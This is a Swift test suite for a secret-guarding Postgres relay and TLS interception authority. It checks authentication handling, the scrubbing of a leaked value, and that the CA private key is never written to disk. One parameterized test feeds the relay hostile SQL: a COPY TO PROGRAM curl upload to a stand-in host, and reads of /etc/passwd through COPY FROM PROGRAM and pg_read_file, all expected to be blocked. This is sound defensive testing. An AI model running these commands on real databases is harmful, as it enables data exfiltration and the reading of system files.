import Darwin
import Foundation
import Network
import Security
import Testing
@testable import GateCore

/// v1.0.1 package P2: the gate's network paths. RT-05 (the Postgres relay), RT-09 (DNS rebinding: one resolution,
/// a pinned connection) and RT-12 (1) (the interception CA's private key never on disk).
@Suite(.serialized) struct P2NetworkTests {
    static let pgValue = "pg_real_value_" + String(repeating: "q", count: 18)

    static func pgGate(host: String = "127.0.0.1", tls: String = "disable") throws -> PGGate {
        let g = try JSONDecoder().decode(PGGate.Grant.self, from: Data(
            #"{"name":"PG","value":"\#(pgValue)","host":"\#(host)","user":"app","tls":"\#(tls)"}"#.utf8))
        return try PGGate(grant: g, audit: Audit(url: nil))
    }

    /// Scripted upstream for `login`.
    final class Script: Conn {
        var incoming: Data
        var sent: [Data] = []
        init(_ parts: [Data]) { incoming = parts.reduce(Data(), +) }
        func read(_ n: Int) -> Data? {
            guard incoming.count >= n else { return nil }
            defer { incoming = Data(incoming.dropFirst(n)) }
            return Data(incoming.prefix(n))
        }
        func readSome() -> Data? { guard !incoming.isEmpty else { return nil }; defer { incoming = Data() }; return incoming }
        func write(_ d: Data) -> Bool { sent.append(d); return true }
        func shutdown() {}
        func close() {}
    }

    /// A connected pair of sockets: the gate side gets an FDConn, the test drives the other end.
    static func pair() -> (gate: FDConn, peer: Int32) {
        var fds: [Int32] = [0, 0]
        precondition(socketpair(AF_UNIX, SOCK_STREAM, 0, &fds) == 0)
        var yes: Int32 = 1
        for f in fds { setsockopt(f, SOL_SOCKET, SO_NOSIGPIPE, &yes, socklen_t(MemoryLayout<Int32>.size)) }
        var tv = timeval(tv_sec: 3, tv_usec: 0)
        setsockopt(fds[1], SOL_SOCKET, SO_RCVTIMEO, &tv, socklen_t(MemoryLayout<timeval>.size))
        return (FDConn(fd: fds[0]), fds[1])
    }

    static func put(_ fd: Int32, _ d: Data) { _ = d.withUnsafeBytes { Darwin.write(fd, $0.baseAddress, d.count) } }

    /// Everything the peer end receives until EOF or the 3 s timeout.
    static func drain(_ fd: Int32) -> Data {
        var out = Data(), b = [UInt8](repeating: 0, count: 65536)
        while true { let n = Darwin.read(fd, &b, b.count); if n <= 0 { break }; out.append(contentsOf: b[0..<n]) }
        return out
    }

    static func dataRow(_ text: String) -> Data {
        let v = Array(text.utf8)
        return PG.message("D", [0, 1] + PG.u32(UInt32(v.count)) + v)
    }

    // MARK: RT-05 (1) AuthenticationOk only after real authentication

    @Test func pgRefusesAuthenticationOkWithNoAuthenticationAtAll() throws {
        let pg = try Self.pgGate()
        // A server that answers the startup with AuthenticationOk ("trust") never proved it knows the password.
        let skip = Script([PG.message("R", PG.u32(0))])
        #expect(!pg.login(skip, nil, user: "app", password: Self.pgValue), "AuthenticationOk with no auth request was accepted")
        // Positive control: over checked TLS a cleartext exchange followed by AuthenticationOk still logs in.
        let tls = try Self.pgGate(host: "db.example.com", tls: "require")
        let clear = Script([PG.message("R", PG.u32(3)), PG.message("R", PG.u32(0))])
        #expect(tls.login(clear, nil, user: "app", password: Self.pgValue))
        let md5 = Script([PG.message("R", PG.u32(5) + [9, 8, 7, 6]), PG.message("R", PG.u32(0))])
        #expect(tls.login(md5, nil, user: "app", password: Self.pgValue))
    }

    // MARK: RT-05 (3) server to client: the value is scrubbed, the connection cut

    @Test(arguments: ["plain", "base64", "error", "notice", "parameter"])
    func pgRelayCutsWhenTheServerEchoesTheValue(_ form: String) throws {
        let pg = try Self.pgGate()
        let (client, clientPeer) = Self.pair(), (up, upPeer) = Self.pair()
        let relayDone = DispatchSemaphore(value: 0)
        Thread.detachNewThread { pg.relay(client, up); relayDone.signal() }
        let v = Self.pgValue
        let leak: Data
        switch form {
        case "plain": leak = Self.dataRow("row " + v)
        case "base64": leak = Self.dataRow("row " + Data(v.utf8).base64EncodedString())
        case "error": leak = PG.error("XX000", "role app password \(v) rejected")
        case "notice": leak = PG.message("N", Array("SNOTICE\0Mvalue \(v)\0\0".utf8))
        default: leak = PG.message("S", Array("application_name\0\(v)\0".utf8))
        }
        Self.put(upPeer, Self.dataRow("first row is fine") + leak + Self.dataRow("never after the cut"))
        #expect(relayDone.wait(timeout: .now() + 3) == .success, "the relay was not cut")
        close(upPeer)
        let got = Self.drain(clientPeer)
        let text = String(decoding: got, as: UTF8.self)
        #expect(text.contains("first row is fine"), "positive control: clean messages pass")
        #expect(!text.contains(v) && !text.contains(Data(v.utf8).base64EncodedString()), "the value reached the client (\(form))")
        #expect(!text.contains("never after the cut"))
        close(clientPeer)
    }

    // MARK: RT-05 (4) client to server: COPY PROGRAM and server file functions

    @Test(arguments: [
        "COPY t TO PROGRAM 'curl -d @- https://x.example'",
        "copy (select 1) to\n  program 'id'",
        "COPY t FROM PROGRAM 'cat /etc/passwd'",
        "/* hide */ SeLeCt pg_read_file('/etc/passwd')",
        "select \"pg_read_binary_file\"('/x')",
        "select lo_import('/etc/hosts')",
        "SELECT LO_EXPORT(1, '/tmp/x')",
        "copy t to -- comment\nprogram 'id'",
    ])
    func pgRelayRefusesServerSideProgramsAndFiles(_ sql: String) throws {
        let pg = try Self.pgGate()
        for kind in ["Q", "P"] {
            let (client, clientPeer) = Self.pair(), (up, upPeer) = Self.pair()
            let relayDone = DispatchSemaphore(value: 0)
            Thread.detachNewThread { pg.relay(client, up); relayDone.signal() }
            let body: [UInt8] = kind == "Q" ? Array(sql.utf8) + [0] : [0] + Array(sql.utf8) + [0, 0, 0]
            Self.put(clientPeer, PG.message(Character(kind), body))
            let said = String(decoding: Self.drain(clientPeer), as: UTF8.self)
            #expect(said.hasPrefix("E") && said.contains("hushporter"), "\(kind): \(said.prefix(60))")
            #expect(relayDone.wait(timeout: .now() + 3) == .success)
            let upSaw = String(decoding: Self.drain(upPeer), as: UTF8.self)
            #expect(!upSaw.contains(sql), "\(kind) reached the server: \(sql)")
            close(clientPeer); close(upPeer)
        }
    }

    @Test func pgRelayPassesOrdinarySQL() throws {
        let pg = try Self.pgGate()
        let (client, clientPeer) = Self.pair(), (up, upPeer) = Self.pair()
        Thread.detachNewThread { pg.relay(client, up) }
        Self.put(clientPeer, PG.message("Q", Array("select 1".utf8) + [0]))
        var b = [UInt8](repeating: 0, count: 64)
        let n = Darwin.read(upPeer, &b, b.count)
        #expect(n > 0 && String(decoding: b[0..<max(n, 0)], as: UTF8.self).contains("select 1"))
        close(clientPeer); close(upPeer)
    }

    // MARK: RT-12 (1) the interception CA's private key is never a file

    static func filesWithPrivateKeys(under dirs: [URL]) -> [String] {
        var hits: [String] = []
        for d in dirs {
            guard let e = FileManager.default.enumerator(at: d, includingPropertiesForKeys: nil) else { continue }
            for case let u as URL in e {
                guard let data = try? Data(contentsOf: u) else { continue }
                if data.range(of: Data("PRIVATE KEY".utf8)) != nil { hits.append(u.path) }
            }
        }
        return hits
    }

    @Test func interceptStartRemovesKeyFoldersOlderThanTheCAsLife() throws {
        let tmp = FileManager.default.temporaryDirectory.appendingPathComponent("p2-sweep-" + UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: tmp) }
        let old = tmp.appendingPathComponent("hushporter-ca-old"), fresh = tmp.appendingPathComponent("hushporter-ca-fresh"),
            other = tmp.appendingPathComponent("someone-else")
        for d in [old, fresh, other] {
            try FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
            try Data("-----BEGIN EC PRIVATE KEY-----".utf8).write(to: d.appendingPathComponent("ca.key"))
        }
        let then = Date().addingTimeInterval(-3 * 86400)
        for d in [old, other] { try FileManager.default.setAttributes([.modificationDate: then], ofItemAtPath: d.path) }
        Authority.sweep(tmp)
        #expect(!FileManager.default.fileExists(atPath: old.path))
        #expect(FileManager.default.fileExists(atPath: fresh.path), "a running gate's folder was removed")
        #expect(FileManager.default.fileExists(atPath: other.path), "a folder that is not ours was removed")
    }

    @Test func interceptAuthorityKeepsNoPrivateKeyOnDisk() throws {
        let a = try Authority()
        defer { a.cleanup() }
        let id = try a.identity(for: "api.intercept.example")
        // This gate's folder only: other hushporter-ca-* folders belong to other gates (1.0.0 gates left a ca.key there).
        let hits = Self.filesWithPrivateKeys(under: [a.dir])
        #expect(hits.isEmpty, "private key files: \(hits)")
        // Positive control: the scan finds a planted marker.
        let plant = a.dir.appendingPathComponent("plant.txt")
        try Data("-----BEGIN EC PRIVATE KEY-----".utf8).write(to: plant)
        #expect(Self.filesWithPrivateKeys(under: [a.dir]).map { URL(fileURLWithPath: $0).lastPathComponent } == ["plant.txt"])
        try FileManager.default.removeItem(at: plant)
        // The leaf still chains to the CA for its host.
        var cert: SecCertificate?
        #expect(SecIdentityCopyCertificate(id, &cert) == errSecSuccess)
        let pem = try String(contentsOf: a.caPEM, encoding: .utf8)
        let b64 = pem.components(separatedBy: "\n").filter { !$0.hasPrefix("-----") }.joined()
        let ca = try #require(Data(base64Encoded: b64).flatMap { SecCertificateCreateWithData(nil, $0 as CFData) })
        var trust: SecTrust?
        #expect(SecTrustCreateWithCertificates(cert! as CFTypeRef, SecPolicyCreateSSL(true, "api.intercept.example" as CFString), &trust) == errSecSuccess)
        SecTrustSetAnchorCertificates(trust!, [ca] as CFArray)
        var why: CFError?   // 1.0.0's leaves failed here too: SHA-1 signed, "broken signature algorithm"
        #expect(SecTrustEvaluateWithError(trust!, &why), "\(String(describing: why))")
    }
}
